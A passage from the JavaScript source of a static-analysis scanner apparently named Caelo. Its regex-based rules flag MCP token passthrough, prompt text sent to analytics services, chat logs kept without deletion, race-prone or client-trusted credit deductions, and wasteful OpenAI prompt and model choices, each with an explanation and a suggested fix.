        if (/create\w*Client\b[\s\S]{0,80}?supabase/i.test(window)) continue;
        add("mcp.token-passthrough", m.index, {
          title: "MCP server forwards the caller's token to another API",
          severity: "high",
          value: `outgoing ${m[0].replace(/[\s:=(,'"]+$/g, "") || "auth"} uses ${direct ? expr.trim().slice(0, 60) : via} taken from the incoming request`,
          why: "Risk: this is the token passthrough anti-pattern the MCP security best practices forbid: the server takes the token its client sent and passes it on unchanged to a downstream API. The server cannot tell whether that token was issued for it, so a token stolen or minted for another service works here, the downstream API cannot tell who is really calling, rate limits and audit logs point at the wrong party, and the MCP server's own access controls are bypassed. The spec says MCP servers MUST NOT accept tokens that were not explicitly issued for the MCP server.",
          fix: `Fix: validate that each incoming token was issued for this MCP server (check the audience claim and issuer), then call the downstream API with a separate credential: the server's own client credentials, or a token obtained for that API through OAuth token exchange (RFC 8693) or an on-behalf-of flow. Reference: ${MCP_SPEC_URL}#token-passthrough. Prove it: a test sends a token minted for a different audience and asserts the server returns 401, and a test with a valid token asserts the downstream request carries the server's own credential, not the caller's token; re-run Caelo and this finding is gone.`,
        });
        break;
      }
    }
  }
}

// ---- Privacy C6: analytics SDKs receiving prompt text ---------------------------------------------
const ANALYTICS_CALL_RE =
  /(?<![\w$])(?:(?:window\.)?posthog\s*\.\s*capture|(?:window\.)?mixpanel\s*\.\s*(?:track|register|people\s*\.\s*set)|(?:window\.)?analytics\s*\.\s*(?:track|identify|page)|amplitude\s*\.\s*(?:track|logEvent)|segment\s*\.\s*track|heap\s*\.\s*track|rudderanalytics\s*\.\s*track|umami\s*\.\s*track|LogRocket\s*\.\s*track|datadogRum\s*\.\s*addAction|ReactGA\s*\.\s*event|(?:window\.)?gtag|sendGAEvent|sendGTMEvent|(?:window\.)?plausible|(?:window\.)?fbq|mp\s*\.\s*track|statsig\s*\.\s*logEvent|(?:window\.)?Intercom)\s*\(/g;
const PROMPT_VALUE_RE =
  /(?<![\w$.])(messages|prompt|userPrompt|user_prompt|userMessage|user_message|userInput|user_input|fullPrompt|full_prompt|chatHistory|chat_history|conversation|input|inputValue|input_value|chatInput|chat_input|question|userQuestion|user_question|query|userQuery|user_query|messageText|message_text|newMessage|new_message|completion|answer|aiResponse|ai_response|reply|(?:req|request)\.body\.(?:messages|prompt|message|question))(?![\w$])(?!\s*\??\.\s*(?:length|usage|id|model|status|role|count|size|trim\(\)\.length)\b)/;

function scanAnalytics(rel, text, python, flow, add) {
  const bareTrack = /from ['"]@vercel\/analytics(?:\/server)?['"]|from ['"]@segment\/analytics-next['"]/.test(text);
  const re = bareTrack ? new RegExp(ANALYTICS_CALL_RE.source.replace("(?:(?:window", "(?:track|(?:window"), "g") : ANALYTICS_CALL_RE;
  for (const m of text.matchAll(re)) {
    const args = inside(text, text.indexOf("(", m.index), 3000);
    // Values only: drop property names so { prompt_length: n } or { question_id } do not count.
    const values = stripStrings(args).replace(/(?<![\w$.?])([A-Za-z_$][\w$]*)\s*:(?!:)/g, " ");
    const exprs = [values, ...interpolations(args, python)];
    const userText = exprs.find((e) => PROMPT_VALUE_RE.test(e));
    const output = !userText && exprs.some((e) => flow.tainted(e, m.index) && !/\.(?:usage|id|model|status|finish_reason|length)\b/.test(e));
    if (!userText && !output) continue;
    const what = userText ? PROMPT_VALUE_RE.exec(userText)[1] : "the model's answer";
    const call = m[0].replace(/\s*\($/, "");
    add("ai-privacy.prompt-to-analytics", m.index, {
      title: "What users type to the AI is sent to an analytics service",
      severity: "medium",
      value: `${call}(...) includes ${what}`,
      why: `Risk: ${call} sends ${userText ? "the text users type into the AI feature" : "the model's answers"} to a third-party analytics service. People type names, emails, health and money questions and pasted documents into chats, so this copies private data to a vendor that is usually not in your privacy policy or data processing agreements, keeps it for its own retention period, and shows it to everyone with dashboard access. A user's deletion request cannot reach it.`,
      fix: "Fix: send events with ids, counts and categories only (for example { chat_id, message_length, model, latency_ms }), never the prompt or answer text. If you need content to improve the product, store it in your own database with consent, redaction and a retention limit. Prove it: type a unique marker such as caelo-canary-123 into the chat, then search the analytics tool's events (PostHog, Mixpanel, Segment debugger, GA4 DebugView) for it: no match. Re-run Caelo and this finding is gone.",
    });
    return; // one per file
  }
}

// ---- Privacy C3: prompts and answers stored with no retention or deletion path ----------------------
// A table counts as holding chat content when its name says so and the stored values are prompt or model
// text. It has a deletion path when any code or SQL deletes from it, a foreign key deletes it with its
// owner (on delete cascade, Prisma onDelete: Cascade), or the project has a retention job or TTL.
const CONVO_TABLE_RE = /message|chat|conversation|completion|prompt|ailog|llmlog|llmcall|airequest|airesponse|generation|transcript|interaction|history|answer|question/;
function normTable(name) {
  const n = String(name).replace(/[^A-Za-z0-9]/g, "").toLowerCase();
  if (n.endsWith("ies")) return n.slice(0, -3) + "y";
  return n.endsWith("s") && !n.endsWith("ss") ? n.slice(0, -1) : n;
}
const RETENTION_RE =
  /expireAfterSeconds|retention_?(?:days|period|policy|window)|retentionDays|RETENTION_\w+|data_?retention|dataRetention|purge_?(?:old|expired|messages|chats|conversations|history)|purgeOld|purgeExpired|delete_?old|deleteOld|delete_?expired|deleteExpired|cleanup_?(?:old|expired|messages|chats|conversations|history)|cleanupOld|cleanupExpired|clean_?up_?old|cron\.schedule\s*\([\s\S]{0,400}?delete/i;
const STORE_CONTENT_KEY_RE =
  /\b(?:content|prompt|completion|response|answer|message|question|reply|output|input|text|user_?message|userMessage|ai_?response|aiResponse|assistant_?message|assistantMessage|body)\b\s*[:=]|["'](?:content|prompt|completion|response|answer|message|question|reply|output|input|text)["']\s*:|role\s*:\s*['"](?:assistant|user)['"]/i;

/** Table names this file deletes from (any ORM or SQL), and whether it schedules retention. */
function retentionDeletes(text) {
  const names = new Set();
  const addName = (n) => n && names.add(normTable(n));
  for (const m of text.matchAll(/\.(?:from|table)\(\s*['"`](\w+)['"`]\s*\)[\s\S]{0,300}?\.delete\(/g)) addName(m[1]);
  for (const m of text.matchAll(/\b(?:prisma|tx|db|client)\s*\.\s*(\w+)\s*\.\s*(?:delete|deleteMany)\s*\(/g)) addName(m[1]);
  for (const m of text.matchAll(/\.delete\(\s*([A-Za-z_$][\w$]*)\s*\)/g)) addName(m[1]);
  for (const m of text.matchAll(/\bDELETE\s+FROM\s+["`]?(?:public\.)?(\w+)/gi)) addName(m[1]);
  for (const m of text.matchAll(/\b([A-Z]\w*)\s*\.\s*(?:deleteMany|deleteOne|findByIdAndDelete|findOneAndDelete|destroy|bulkDelete)\s*\(/g)) addName(m[1]);
  for (const m of text.matchAll(/\b(\w+)\s*\.\s*objects\b[^\n]{0,200}?\.delete\(\s*\)/g)) addName(m[1]);
  for (const m of text.matchAll(/query\(\s*(\w+)\s*\)[^\n]{0,200}?\.delete\(/g)) addName(m[1]);
  if (/deleteDoc\s*\(|\.doc\([^)]*\)\s*\.delete\(\)|recursiveDelete|\.delete\(\)/.test(text)) for (const m of text.matchAll(/collection\(\s*(?:\w+\s*,\s*)?['"`](\w+)['"`]/g)) addName(m[1]);
  return { names, retention: RETENTION_RE.test(text) };
}

const SDK_NAMESPACE_BEFORE_RE = /\b(?:openai|litellm|anthropic|cohere|groq|mistralai|together)\s*\.\s*$/;
/** Places this AI file stores chat content in a table that looks like chat history. */
function retentionStores(rel, text, python, flow) {
  const out = [];
  const consider = (index, table, argsAt) => {
    const t = normTable(table);
    if (!CONVO_TABLE_RE.test(t)) return;
    const args = argsAt === -1 ? text.slice(index, index + 800) : inside(text, argsAt, 4000);
    const parts = [stripStrings(args), ...interpolations(args, python)];
    const content = STORE_CONTENT_KEY_RE.test(args) || parts.some((p) => flow.tainted(p, index) || USER_TEXT_NAME_RE.test(p));
    if (content) out.push({ index, table, norm: t });
  };
  for (const m of text.matchAll(/\.(?:from|table)\(\s*['"`](\w+)['"`]\s*\)\s*\.\s*(?:insert|upsert)\s*\(/g)) consider(m.index, m[1], m.index + m[0].length - 1);
  for (const m of text.matchAll(/\b(?:prisma|tx|db)\s*\.\s*(\w+)\s*\.\s*(?:create|createMany|upsert)\s*\(/g)) consider(m.index, m[1], m.index + m[0].length - 1);
  for (const m of text.matchAll(/\.insert\(\s*(\w+)\s*\)\s*\.\s*values\s*\(/g)) consider(m.index, m[1], m.index + m[0].length - 1);
  for (const m of text.matchAll(/\b([A-Z]\w*)\s*\.\s*(?:create|insertMany|objects\s*\.\s*create)\s*\(|\bnew\s+([A-Z]\w*)\s*\(\s*\{/g)) {
    // new Model({...}) is a store only when it is saved (mongoose), not any class built from an object.
    if (m[2] && !/\.save\s*\(/.test(text.slice(m.index, m.index + 1500))) continue;
    // openai.ChatCompletion.create (the pre-1.0 SDK) and its siblings call the model; they store nothing.
    if (m[1] && (m[1] === "ChatCompletion" || SDK_NAMESPACE_BEFORE_RE.test(text.slice(Math.max(0, m.index - 20), m.index)) || new RegExp(String.raw`from\s+(?:openai|litellm)\s+import\b[^\n]*\b${m[1]}\b`).test(text))) continue;
    consider(m.index, m[1] || m[2], text.indexOf("(", m.index + (m[1] || "new " + m[2]).length));
  }
  for (const m of text.matchAll(/\bINSERT\s+INTO\s+["`]?(?:public\.)?(\w+)/gi)) consider(m.index, m[1], -1);
  for (const m of text.matchAll(/(?:addDoc|setDoc)\s*\(\s*(?:collection|doc)\s*\(\s*(?:\w+\s*,\s*)?['"`](\w+)['"`]|collection\(\s*['"`](\w+)['"`]\s*\)\s*\.\s*add\s*\(/g)) consider(m.index, m[1] || m[2], -1);
  if (python) for (const m of text.matchAll(/\.add\(\s*([A-Z]\w*)\s*\(/g)) consider(m.index, m[1], text.indexOf("(", m.index + m[0].length - 1));
  return out;
}

/** Cascade deletes and deletes declared in SQL migrations or a Prisma schema. */
function schemaDeletes(text, prisma) {
  const names = new Set();
  if (prisma) {
    for (const m of text.matchAll(/^[^\S\n]*model\s+(\w+)\s*\{/gm)) {
      const body = inside(text, text.indexOf("{", m.index), 20000);
      if (/onDelete\s*:\s*Cascade/.test(body)) names.add(normTable(m[1]));
      const map = /@@map\(\s*"(\w+)"\s*\)/.exec(body);
      if (map && /onDelete\s*:\s*Cascade/.test(body)) names.add(normTable(map[1]));
    }
    return names;
  }
  for (const m of text.matchAll(/create\s+table\s+(?:if\s+not\s+exists\s+)?["`]?(?:public\.)?(\w+)["`]?\s*\(/gi)) {
    if (/on\s+delete\s+cascade/i.test(inside(text, text.indexOf("(", m.index), 20000))) names.add(normTable(m[1]));
  }
  for (const m of text.matchAll(/alter\s+table\s+(?:only\s+)?["`]?(?:public\.)?(\w+)["`]?[^;]{0,600}on\s+delete\s+cascade/gi)) names.add(normTable(m[1]));
  for (const m of text.matchAll(/\bdelete\s+from\s+["`]?(?:public\.)?(\w+)/gi)) names.add(normTable(m[1]));
  return names;
}

function retentionFindings(perFile, sqlFiles) {
  const deletes = new Set();
  let retention = false;
  const stores = [];
  for (const f of perFile) {
    const r = f.retention;
    if (!r) continue;
    for (const n of r.deletes) deletes.add(n);
    retention ||= r.marker;
    for (const s of r.stores) stores.push({ file: f.file, ...s });
  }
  for (const f of sqlFiles || []) {
    if (!/\.sql$/i.test(f.relPath) || !f.text) continue;
    for (const n of schemaDeletes(f.text, false)) deletes.add(n);
    retention ||= RETENTION_RE.test(f.text) || /pg_cron|cron\.schedule/i.test(f.text) && /delete\s+from/i.test(f.text);
  }
  if (retention) return [];
  const out = [];
  const seen = new Set();
  for (const s of stores) {
    if (deletes.has(s.norm) || seen.has(s.norm)) continue;
    seen.add(s.norm);
    out.push({
      file: s.file,
      line: s.line,
      ruleId: "ai-privacy.unbounded-retention",
      title: "Chat prompts and answers are stored forever, with no way to delete them",
      severity: "medium",
      value: `${s.table} stores prompt or model text; no code, SQL or cascade in this project deletes from it and no retention job was found`,
      why: `Risk: every prompt and answer saved to ${s.table} stays there for good. Chats hold names, health and money details and pasted documents, so the table keeps growing as a store of personal data that a breach exposes in full, and a user who asks to have their data deleted (a right under GDPR and similar laws) cannot be served, because nothing in the app removes these rows.`,
      fix: `Fix: add a deletion path and a retention limit: a 'delete conversation' and 'delete my account' action that removes ${s.table} rows for that user (or a foreign key to the user with on delete cascade), plus a scheduled job (pg_cron, a cron route, or a TTL index) that deletes rows older than your stated retention, for example 30 or 90 days, and say so in the privacy policy. Prove it: a test creates a chat for a user, deletes the account (or ages a row past the limit and runs the job), and asserts no ${s.table} rows remain for that user; re-run Caelo and this finding is gone.`,
      confidence: "needs_review",
      candidate: true,
    });
  }
  return out;
}

// ==== Held-back AI spend leaks ======================================================================
// Two checks from the AI spend study (ops/reports/ai-spend-leak-study-2026-12-07.md, section 9) that
// were tightened on the 1,247 study repos but not shipped for lack of held-out evidence. Ported as
// written in scratch/ai-spend-study/tight-ac.mjs: usage or credits trusted from the client, and a
// credit balance read then written back without a transaction, lock or conditional update.
const CREDIT_BAL = String.raw`(?:\w*credits?(?:_?balance|_?remaining|_?left|Balance|Remaining|Left|_?messages)?\w*|tokens?_?(?:balance|remaining|left)|tokenBalance|tokensRemaining|tokensLeft|generations?_?(?:left|remaining)|generationsLeft|generationsRemaining|messages?_?(?:left|remaining)|messagesLeft|messagesRemaining|quota_?remaining|remaining_?(?:credits|tokens|generations|messages|quota))`;
const CREDIT_LOCKED = /\$transaction|runTransaction|\.transaction\(|\bBEGIN\b|FOR UPDATE|with_for_update|select_for_update|forUpdate\(/i;
const CREDIT_ATOMIC = /\bdecrement\s*:|\bincrement\s*:|FieldValue\.increment|\bincrement\(|\$inc\b|\bF\(['"]|sql`/;
const CREDIT_COND_AFTER = new RegExp(String.raw`^[^;]{0,400}?\.(?:eq|gte|gt|lte|match)\(\s*['"](?:${CREDIT_BAL})['"]`);
const CREDIT_COND_WHERE = /where\s*:\s*\{[^}]*:\s*\w+\.\w+[^}]*\}/;
const CREDIT_WRITE_RE = /\.update\(\s*\{|\.set\(\s*\{|\.upsert\(\s*\{|\bdata\s*:\s*\{|updateDoc\([^,]+,\s*\{|update_one\([^,]+,\s*\{/g;
const CREDIT_CLIENTISH = /['"]use client['"]|from ['"]react['"]|useState\(|useEffect\(|<template>|onMount\(/;
const CREDIT_SERVERISH = /['"]use server['"]|Deno\.serve|from ['"]express['"]|require\(['"]express['"]\)|export (?:async )?function (?:POST|GET|PUT)\b|export default (?:async )?function handler|from fastapi|from flask|@app\.|createServerFn|httpAction|\.server\.[jt]sx?$/;
const CREDIT_SERVER_PATH = /(?:^|\/)(?:api|server|functions|supabase\/functions|backend|routes|lambda|workers?)\/|\.server\.[jt]sx?$|(?:^|\/)route\.[jt]sx?$/;
const CREDIT_ADMIN = /(?:^|\/)admin\/|isAdmin|is_admin|role\s*[!=]==?\s*['"](?:admin|owner|superadmin)|requireAdmin|has_role\([^)]*admin|['"]admin['"]\s*\)/i;
const CREDIT_PAYMENT = /stripe|webhook|signature|verifyPayment|razorpay|paystack|lemonsqueezy|paddle|checkout\.sessions|payment_intent|paypal/i;
const CREDIT_AMOUNT = /credit|tokens?_?used|tokensUsed|input_?tokens|output_?tokens|inputTokens|outputTokens|total_?tokens|totalTokens|usage|cost|amount/i;

function creditObjectAt(text, open) {
  let d = 0;
  for (let i = open; i < text.length && i < open + 3000; i++) {
    const c = text[i];
    if (c === "{") d++;
    else if (c === "}" && --d === 0) return text.slice(open, i + 1);
  }
  return text.slice(open, open + 600);
}

/** A balance read: .credits or ["credits"] (supabase-py rows, dicts). */
const CREDIT_ACCESS = String.raw`(?:\.(?:${CREDIT_BAL})\b|\[\s*['"](?:${CREDIT_BAL})['"]\s*\])`;
const reEscape = (s) => s.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");

/**
 * True when the top-level function holding `index` is never called: not exported, and its name is not
 * used anywhere else in the file. Code nothing runs cannot race.
 */
function inUncalledFunction(text, index, python) {
  const defRe = python ? /^(?:async[ \t]+)?def[ \t]+(\w+)/gm : /^(export[ \t]+(?:default[ \t]+)?)?(?:async[ \t]+)?(?:function[ \t]*\*?[ \t]*(\w+)|(?:const|let|var)[ \t]+(\w+)[ \t]*=[ \t]*(?:async[ \t]*)?(?:\([^)]*\)|\w+)[ \t]*=>)/gm;
  let last = null;
  for (const m of text.matchAll(defRe)) { if (m.index > index) break; last = m; }
  if (!last) return false;
  if (python ? false : Boolean(last[1])) return false;
  const name = python ? last[1] : last[2] || last[3];
  if (!name || (python && /^(?:main|handler|lambda_handler)$/.test(name))) return false;
  // Python route handlers carry a decorator; a decorated function is called by its framework.
  if (python && /@\w[\w.]*\([^\n]*\)?\s*$/.test(text.slice(Math.max(0, last.index - 300), last.index))) return false;
  const uses = text.match(new RegExp(String.raw`\b${reEscape(name)}\b`, "g")) || [];
  if (!python && new RegExp(String.raw`\bexport\s*\{[^}]*\b${reEscape(name)}\b|module\.exports\b[^\n]*\b${reEscape(name)}\b|exports\.${reEscape(name)}\b`).test(text)) return false;
  return uses.length <= 1;
}

/** Balance written back as (balance read earlier) minus cost, with nothing serialising the two. */
function nonAtomicCredit(text, python = false) {
  const hits = [];
  const fromBal = new Set();
  const deducted = new Set();
  for (const m of text.matchAll(new RegExp(String.raw`\b(?:const|let|var)?\s*(\w+)\s*=\s*[^;\n]*${CREDIT_ACCESS}`, "g"))) fromBal.add(m[1]);
  for (const m of text.matchAll(/\b(\w+)\s*(?:-=|=\s*[^;\n]*\b\1\b[^;\n]*\s-\s)/g)) deducted.add(m[1]);
  for (const m of text.matchAll(new RegExp(String.raw`\b(?:const|let|var)?\s*(\w+)\s*=\s*[^;\n]*(?:${CREDIT_ACCESS}|\b(?:${[...fromBal].join("|") || "\\b_none_"})\b)[^;\n]*\s-\s`, "g"))) { fromBal.add(m[1]); deducted.add(m[1]); }
  const guarded = (at) => CREDIT_LOCKED.test(text.slice(Math.max(0, at - 3000), at)) || inUncalledFunction(text, at, python);
  for (const w of text.matchAll(CREDIT_WRITE_RE)) {
    const obj = creditObjectAt(text, w.index + w[0].length - 1);
    for (const f of obj.matchAll(new RegExp(String.raw`['"]?(${CREDIT_BAL})['"]?\s*:\s*([^,}\n]+)`, "g"))) {
      const expr = f[2];
      const direct = new RegExp(String.raw`${CREDIT_ACCESS}[^,}]*\s-\s|\s-\s[^,}]*${CREDIT_ACCESS}`).test(expr) || /Math\.max\(\s*0\s*,[^)]*\.\w*credit\w*[^)]*-/i.test(expr);
      const viaVar = [...fromBal].some((v) => deducted.has(v) && new RegExp(String.raw`^\s*\(?\s*${v}\b`).test(expr));
      if (!direct && !viaVar) continue;
      if (guarded(w.index) || CREDIT_ATOMIC.test(expr)) continue;
      if (CREDIT_COND_AFTER.test(text.slice(w.index)) || CREDIT_COND_WHERE.test(text.slice(Math.max(0, w.index - 300), w.index))) continue;
      hits.push({ index: w.index, value: `${f[1]}: ${expr}`.slice(0, 100) });
    }
  }
  // An ORM object changed in memory and saved: user.credits -= 1; session.commit() (or .save()). Two
  // requests load the same row, each subtracts from its own copy, and the last save wins.
  for (const m of text.matchAll(new RegExp(String.raw`\b(\w+)\.(${CREDIT_BAL})\s*-=\s*([^\n;]+)`, "g"))) {
    const after = text.slice(m.index, m.index + 800);
    if (!/\.commit\(|\.save\(|\.flush\(|\.put\(|\.update\(/.test(after)) continue;
    if (guarded(m.index) || /\bF\(['"]/.test(after)) continue;
    hits.push({ index: m.index, value: `${m[1]}.${m[2]} -= ${m[3].trim()}`.slice(0, 100) });
  }
  return hits;
}

/**
 * Names that carry an amount from the request: destructured from the JSON body, read off req.body,
 * fields of a FastAPI body model, or keys of Flask's request.json.
 */
function requestAmountNames(text) {
  const names = new Set();
  for (const m of text.matchAll(/(?:const|let|var)\s*\{([^}]*)\}\s*=\s*(?:await\s+)?(?:req\.body|request\.body|req\.json\(\)|request\.json\(\)|body)(?!\w)/g))
    for (const part of m[1].split(",")) { const n = part.split(":").pop().split("=")[0].trim(); if (CREDIT_AMOUNT.test(n)) names.add(n); }
  for (const m of text.matchAll(/(?:const|let|var)\s+(\w+)\s*=\s*(?:Number\(|parseInt\(|parseFloat\()?\s*(?:req\.body|request\.body|body)\.(\w+)/g)) if (CREDIT_AMOUNT.test(m[2])) names.add(m[1]);
  for (const m of text.matchAll(/(?:req\.body|request\.body)\.(\w+)/g)) if (CREDIT_AMOUNT.test(m[1])) names.add(`req.body.${m[1]}`);
  // FastAPI: a handler parameter typed with a pydantic model declared here; its amount fields.
  const models = [...text.matchAll(/^class\s+(\w+)\((?:\w+\.)?BaseModel\)/gm)].map((m) => m[1]);
  // Only in a file with route handlers: a pydantic model is also an ordinary internal data type.
  if (models.length && /^[^\S\n]*@\w+\.(?:post|put|patch|get|delete|api_route)\(/m.test(text)) {
    for (const m of text.matchAll(new RegExp(String.raw`\b(\w+)\s*:\s*(?:${models.join("|")})\b`, "g")))
      for (const f of text.matchAll(new RegExp(String.raw`\b${m[1]}\.(\w+)`, "g"))) if (CREDIT_AMOUNT.test(f[1])) names.add(`${m[1]}.${f[1]}`);
  }
  // Flask and Starlette JSON bodies: data = request.json / request.get_json() / await request.json().
  for (const m of text.matchAll(/\b(\w+)\s*=\s*(?:await\s+)?request\.(?:json\b(?:\(\))?|get_json\(\))/g))
    for (const f of text.matchAll(new RegExp(String.raw`\b${m[1]}(?:\[\s*['"](\w+)['"]\s*\]|\.get\(\s*['"](\w+)['"])`, "g"))) {
      const key = f[1] || f[2];
      if (CREDIT_AMOUNT.test(key)) names.add(f[0]);
    }
  return names;
}

/** The browser writes its own balance, or a server route stores usage or credits taken from the request. */
function clientTrustedUsage(rel, text) {
  const hits = [];
  const server = CREDIT_SERVERISH.test(text) || CREDIT_SERVER_PATH.test(rel);
  if (!server && CREDIT_CLIENTISH.test(text)) {
    for (const m of text.matchAll(/\.rpc\(\s*['"`](\w*(?:consume|deduct|decrement|spend|use|charge|subtract|debit)\w*(?:credit|token|usage|quota|generation)\w*|\w*(?:credit|token|usage|quota|generation)\w*(?:consume|deduct|decrement|spend|use|charge|subtract|debit)\w*)['"`]/gi))
      hits.push({ index: m.index, value: `browser calls ${m[0].slice(0, 90)}` });
    for (const w of text.matchAll(CREDIT_WRITE_RE)) {
      const obj = creditObjectAt(text, w.index + w[0].length - 1);
      if (new RegExp(String.raw`['"]?(${CREDIT_BAL})['"]?\s*:\s*(?![\s'"]*(?:true|false|null)\b)`).test(obj)) hits.push({ index: w.index, value: `browser writes ${obj.slice(0, 90).replace(/\s+/g, " ")}` });
    }
    return hits;
  }
  if (!server || CREDIT_ADMIN.test(rel) || CREDIT_ADMIN.test(text) || CREDIT_PAYMENT.test(text)) return hits;
  const names = requestAmountNames(text);
  if (!names.size) return hits;
  const used = (n, s) => new RegExp(String.raw`(?<!\w)${reEscape(n)}(?!\w)`).test(s);
  for (const w of text.matchAll(CREDIT_WRITE_RE)) {
    const obj = creditObjectAt(text, w.index + w[0].length - 1);
    for (const n of names) {
      if (new RegExp(String.raw`['"]?(?:${CREDIT_BAL}|\w*(?:tokens_?used|tokensUsed|usage|cost)\w*)['"]?\s*:\s*[^,}\n]*(?<!\w)${reEscape(n)}(?!\w)`).test(obj)) { hits.push({ index: w.index, value: `${n} from the request -> ${obj.slice(0, 80).replace(/\s+/g, " ")}` }); break; }
    }
  }
  for (const m of text.matchAll(/\.rpc\(\s*['"`](\w*(?:credit|token|usage|quota)\w*)['"`]\s*,\s*\{([^}]*)\}/gi))
    for (const n of names) if (used(n, m[2])) { hits.push({ index: m.index, value: `${n} from the request -> ${m[0].slice(0, 80)}` }); break; }
  // A balance changed in SQL (UPDATE users SET credits = credits - :c ... {"c": body.cost}) or on an
  // ORM object (user.credits -= body.cost), with the amount taken from the request.
  const sinks = new RegExp(String.raw`UPDATE\s+["\x60]?\w+["\x60]?\s+SET\s+["\x60]?(?:${CREDIT_BAL})["\x60]?\s*=|\b\w+(?:\.(?:${CREDIT_BAL})|\[\s*['"](?:${CREDIT_BAL})['"]\s*\])\s*[-+]?=(?!=)`, "gi");
  for (const m of text.matchAll(sinks)) {
    const stmt = text.slice(m.index, m.index + 300).split(/\n\s*\n|;\s*\n/)[0];
    // Report at the start of the line: the SQL itself sits inside a string literal.
    const at = text.lastIndexOf("\n", m.index) + 1 + (/^\s*/.exec(text.slice(text.lastIndexOf("\n", m.index) + 1))[0].length);
    for (const n of names) if (used(n, stmt)) { hits.push({ index: Math.min(at, m.index), value: `${n} from the request -> ${stmt.slice(0, 80).replace(/\s+/g, " ")}` }); break; }
  }
  return hits;
}

// ---- Price savings ---------------------------------------------------------------------------------
// OpenAI caches a prompt by itself, but only the part that starts the same way on every request (at
// least 1,024 tokens). Per-request data at the very start of a long prompt (the user's name, their
// record, the question) makes every prompt different from the first character, so nothing is cached.
const OPENAI_CALL_RE = /\bchat\.completions\.create\(|\bresponses\.create\(|\bnew\s+OpenAI\(|\bOpenAI\(\s*(?:api_key|\))|\bAzureOpenAI\(|["'`]https:\/\/api\.openai\.com\/v1\/(?:chat\/completions|responses)/;
// Data that is the same for every caller (dates, the app's own constants) does not break the prefix in
// a way worth a finding: a date changes once a day.
const STABLE_EXPR_RE = /\b(?:date|today|now|year|month|time(?:stamp)?|locale|lang(?:uage)?|version|env|config|APP_\w+)\b/i;
const CONSTANT_EXPR_RE = /^\s*[A-Z][A-Z0-9_.]*\s*$/;
const PREFIX_CHARS = 4096; // about 1,024 tokens at 4 characters a token
// Data about this caller or this request.
const PER_REQUEST_RE = /(?:user|customer|client|account|profile|member|name|email|query|question|input|message|text|content|request|req|body|params|context|history|data|doc|record|item|product|order|ticket|company|lead|resume|transcript|file|page|article|topic|task|goal)/i;
// The literal is the prompt: assigned to a prompt-like name, or passed as system, instructions or content.
const PROMPT_SLOT_RE = /(?:system|instructions?|prompt|content|template)\w*\s*["'\]]?\s*[:=(]\s*[fFrR]{0,2}(?:"""|'''|`)$/i;

function scanBrokenPrefix(text, python, add) {
  if (!OPENAI_CALL_RE.test(text)) return;
  for (const lit of longLiterals(text, python)) {
    // The first per-request value sits near the very start and a long fixed text follows it.
    if (lit.stable < 0 || lit.stable > 200 || lit.fixed - lit.stable < PREFIX_CHARS) continue;
    const expr = lit.expr.trim();
    if (STABLE_EXPR_RE.test(expr) || CONSTANT_EXPR_RE.test(expr) || !PER_REQUEST_RE.test(expr)) continue;
    // The first character inside the quotes (a Python literal is reported from its prefix and quotes).
    const open = python ? lit.index + (/^[fFrR]*(?:"""|''')/.exec(text.slice(lit.index)) || [""])[0].length : lit.index;
    const before = text.slice(Math.max(0, open - 160), open);
    if (!PROMPT_SLOT_RE.test(before)) continue;
    const lineStart = text.lastIndexOf("\n", open - 1) + 1;
    const indent = /^\s*/.exec(text.slice(lineStart))[0].length;
    const tokens = Math.round((lit.fixed - lit.stable) / 4);
    add("ai-spend.prompt-cache-broken-prefix", lineStart + indent, {
      title: "Per-request data at the start of a long OpenAI prompt stops prompt caching",
      severity: "low",
      value: `the prompt opens with ${expr.slice(0, 60)} (per-request data), then about ${tokens.toLocaleString("en-US")} tokens of fixed text`,
      why: "Overpaid: OpenAI caches the part of a prompt that starts the same way on every request (at least 1,024 tokens) and bills it at a large discount, by itself, with no code change. This prompt starts with data that differs per request, so no two prompts share a long opening and the fixed text after it is billed at the full input price every time.",
      fix: "Fix: put the fixed instructions first (as the system message or instructions) and move the per-request part to the end, or into the user message. Prove it: send two requests with different users and check that usage.prompt_tokens_details.cached_tokens on the second one is above 0.",
    });
  }
}

// A top-tier model asked for a short label: a category, a yes or no, one extracted field.
const TOP_MODEL_RE = /["'`](?:claude-(?:3-)?opus[\w.-]*|claude-opus[\w.-]*|gpt-5(?:\.\d)?-pro[\w.-]*|gpt-5\.5[\w.-]*|o1-pro[\w.-]*|o3-pro[\w.-]*|gpt-4\.5[\w.-]*)["'`]/g;
const SIMPLE_TASK_NAME_RE = /\b(?:def|function|const|async\s+function)\s+\w*(?:classif|categori[sz]|label|sentiment|detect_?lang|language_?detect|is_?spam|spam_?check|intent|moderat|yes_?no|route_?query|pick_?category)\w*/gi;
const SHORT_OUTPUT_RE = /\bmax_(?:output_|completion_)?tokens\s*[:=]\s*(\d{1,3})\b|\bmaxTokens\s*:\s*(\d{1,3})\b|\bmax_tokens_to_sample\s*[:=]\s*(\d{1,3})\b/;
const FUNCTION_START_RE = /\b(?:def|function|async\s+function)\s+\w+|\bconst\s+\w+\s*=\s*(?:async\s*)?\(/g;

function scanExpensiveModel(text, add) {
  for (const m of text.matchAll(TOP_MODEL_RE)) {
    const call = text.slice(Math.max(0, m.index - 300), m.index + 400);
    if (!AI_CALL_RE.test(call)) continue;
    const short = SHORT_OUTPUT_RE.exec(call);
    const limit = short ? Number(short[1] || short[2] || short[3]) : 0;
    if (!limit) continue;
    // The function the call sits in (the nearest one above it) is named for a simple task.
    const above = text.slice(Math.max(0, m.index - 1500), m.index);
    const named = [...above.matchAll(SIMPLE_TASK_NAME_RE)].pop();
    const nearest = [...above.matchAll(FUNCTION_START_RE)].pop();
    const simple = Boolean(named && (!nearest || nearest.index <= named.index));
    if (!(limit <= 32 || (simple && limit <= 256))) continue;
    const lineStart = text.lastIndexOf("\n", m.index) + 1;
    add("ai-spend.expensive-model-for-simple-task", lineStart + /^\s*/.exec(text.slice(lineStart))[0].length, {
      title: "A top-tier model is used for a short label",
      severity: "low",
      value: `${m[0].slice(1, -1)} with an output cap of ${limit} tokens${simple ? " in " + named[0].replace(/^.*\s/, "") : ""}`,
      why: "Overpaid: the call asks the most expensive model for a few tokens of output (a label, a category, a yes or no). Small models do this kind of task about as well at a small fraction of the price, and every call here pays the top-tier rate.",
      fix: "Fix: run this call on a small model (a Haiku or mini model) and keep the top model for open-ended work. Prove it: replay a labelled sample of 100 past inputs through both models and check that the small model's labels agree with the current ones before switching.",
    });
  }
}

function scanCreditLeaks(rel, text, sel, add) {
  if (sel.has("ai-spend.client-trusted-usage")) {
    for (const h of clientTrustedUsage(rel, text)) add("ai-spend.client-trusted-usage", h.index, {
